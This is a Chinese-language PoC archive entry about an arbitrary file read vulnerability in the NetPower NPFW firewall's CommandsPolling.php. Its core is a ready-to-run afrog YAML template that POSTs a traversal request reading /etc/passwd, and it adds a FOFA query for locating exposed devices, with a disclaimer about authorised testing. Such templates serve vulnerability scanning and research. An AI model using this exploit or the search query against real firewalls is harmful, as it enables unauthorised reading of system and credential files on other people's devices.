---
title: 'netpower-firewall-npfw-commands-polling-fileread: 中科网威 NPFW防火墙 CommandsPolling.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: netpower firewall npfw
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netpower-firewall-npfw-commands-polling-fileread.yaml
biupoc_url: https://poc.biu.life/ti/FPctxkc0odorJePEhoiIrV5kRkRWB5bO0iyxN8Ct7xqGwFHYVQPfrRNL6tld3VW9rL8jAaoliZNa_ds0_2aVORXHDexpdDWA1fJrtWMZbwVTmOSMbEVFjYUse0FaF-vDQPSrw0_rqhngUup7oO4msLd0qazd4g_FNOVWjN99EMM8-viHUvyRpN76Rg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81-NPFW%E9%98%B2%E7%81%AB%E5%A2%99-CommandsPolling.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20NPFW%E9%98%B2%E7%81%AB%E5%A2%99%20CommandsPolling.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/2274.html
- https://github.com/DSO-Lab/pocscan
---

# netpower-firewall-npfw-commands-polling-fileread: 中科网威 NPFW防火墙 CommandsPolling.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FPctxkc0odorJePEhoiIrV5kRkRWB5bO0iyxN8Ct7xqGwFHYVQPfrRNL6tld3VW9rL8jAaoliZNa_ds0_2aVORXHDexpdDWA1fJrtWMZbwVTmOSMbEVFjYUse0FaF-vDQPSrw0_rqhngUup7oO4msLd0qazd4g_FNOVWjN99EMM8-viHUvyRpN76Rg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：netpower firewall npfw
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

中科网威 NPFW防火墙 存在任意文件读取漏洞，由于代码过滤不足，可读取服务器任意文件fofa: "中科网威" && "/direct"

## PoC

```yaml
id: netpower-firewall-npfw-commands-polling-fileread

info:
  name: 中科网威 NPFW防火墙 CommandsPolling.php 任意文件读取漏洞
  author: daffainfo
  severity: critical
  description: |-
    中科网威 NPFW防火墙 存在任意文件读取漏洞，由于代码过滤不足，可读取服务器任意文件
    fofa: "中科网威" && "/direct"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20NPFW%E9%98%B2%E7%81%AB%E5%A2%99%20CommandsPolling.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: netpower,traversal,fileread
  created: 2025/03/19

rules:
  r0:
    request:
      method: POST
      path: /direct/polling/CommandsPolling.php
      body: |
        command=ping&filename=%2Fetc%2Fpasswd&cmdParam=
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_netpower-firewall-npfw-commands-polling-fileread-中科网威-npfw防火墙-commandspolling-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_netpower-firewall-npfw-commands-polling-fileread-中科网威-npfw防火墙-commandspolling-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/netpower-firewall-npfw-commands-polling-fileread.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81-NPFW%E9%98%B2%E7%81%AB%E5%A2%99-CommandsPolling.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/webapp/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81/%E4%B8%AD%E7%A7%91%E7%BD%91%E5%A8%81%20NPFW%E9%98%B2%E7%81%AB%E5%A2%99%20CommandsPolling.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.ddosi.org/iot-vulnerability-wiki/
- https://github.com/Threekiii/Awesome-POC
- https://www.saury.net/2274.html
- https://github.com/DSO-Lab/pocscan
